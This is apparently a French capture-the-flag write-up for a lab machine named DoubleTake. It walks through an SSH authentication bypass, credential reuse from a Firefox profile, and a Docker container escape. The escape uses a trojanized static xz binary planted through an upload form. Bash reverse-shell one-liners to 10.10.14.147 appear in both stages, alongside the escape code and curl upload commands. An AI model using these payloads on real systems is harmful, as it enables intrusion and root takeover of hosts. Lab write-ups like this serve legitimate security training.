  # DoubleTake

	echo "10.129.162.182 doubletake.htb" >> /etc/hosts
	sudo masscan -p1-65535,U:1-65535 10.129.162.182 -e tun0 > ports.txt
	sudo nmap -p- -sV -T4 -A 10.129.162.182 -oN nmap.txt

Scans classiques.

	PORT   STATE SERVICE VERSION
	22/tcp open  ssh     OpenSSH 10.6 (protocol 2.0)
	80/tcp open  http    nginx 1.24.0, Basic auth realm "Zentara", 401 sur tout

Machine Alpine vulnérable au CVE-2026-123158 SSHole : le compte alpine a * dans son champ shadow (convention BSD pour désactiver l'auth par mot de passe), mais crypt() renvoie aussi la chaîne * en cas d'échec au lieu de NULL et son implémentation SHA-256/512 échoue silencieusement sur une clé de plus de 256 octets. Le correctif OpenSSH de CVE-2016-6210 (emprunt d'un sel $6$ d'un autre compte quand le champ shadow est trop court) fait alors passer ce mot de passe trop long par la voie SHA-512, qui renvoie * et matche le shadow. Il faut deux tentatives sur la même connexion TCP (la première amorce le sel en cache, la seconde recharge * via un nouvel appel getspnam()).

	nc -lvnp 9001
	python3 sshhole-repro.py -t doubletake.htb -u alpine -l 300 -c "bash -i >&/dev/tcp/10.10.14.147/9001 0>&1"

Voir :
- https://github.com/predkambrij/sshhole-repro

Shell dans un conteneur Alpine. Un profil Firefox est présent dans le /home de alpine avec les credentials web de bob en B64, qui se réutilisent directement en SSH : 

	ssh bob@doubletake.htb
	cat ~/user.txt

## Élévation de privilèges

L'application web Zentara est une plateforme d'agents IA dont la page Status révèle Docker Engine 29.5.0, vulnérable au CVE-2026-41567. La page Deploy accepte des archives .tar/.tar.gz/.tar.xz et les transmet sans validation à PUT /containers/{id}/archive du démon Docker, qui résout le binaire de décompression depuis le système de fichiers du conteneur plutôt que celui de l'hôte et l'exécute avec les privilèges du démon (root sur l'hôte, CAP_SYS_ADMIN).

Voir :
- https://github.com/moby/moby/security/advisories/GHSA-x86f-5xw2-fm2r

Exploitation en deux temps : un premier upload (workspace=/) plante un /usr/bin/xz trojanisé dans le conteneur (binaire statique qui, une fois exécuté par le démon, mount /proc et chroot dans /proc/1/root pour sortir côté hôte avant de lancer un reverse shell) ; un second upload, n'importe quelle archive .tar.xz, force le démon à invoquer ce binaire planté pour la décompresser :

	// xz.c : mount("proc","/proc","proc",0,NULL); chroot("/proc/1/root"); chdir("/");
	// execl("/bin/bash","bash","-c","bash -i >&/dev/tcp/10.10.14.147/4444 0>&1",NULL);
	mkdir -p pkg/usr/bin
	gcc -static -o pkg/usr/bin/xz xz.c
	tar -C pkg -cf plant.tar usr/bin/xz

	curl -u bob:<PASS> -F 'archive=@plant.tar' -F 'workspace=/' http://doubletake.htb/deploy

	echo x > t && tar cf - t | xz > trigger.tar.xz
	nc -lvnp 4444
	curl -u bob:<PASS> -F 'archive=@trigger.tar.xz' -F 'workspace=/workspace' http://doubletake.htb/deploy

Le binaire planté tourne avec les capacités du process Docker lui-même (pas celles du conteneur), d'où l'évasion vers l'hôte via le namespace PID vu par le démon.
      
	  cat /root/root.txt

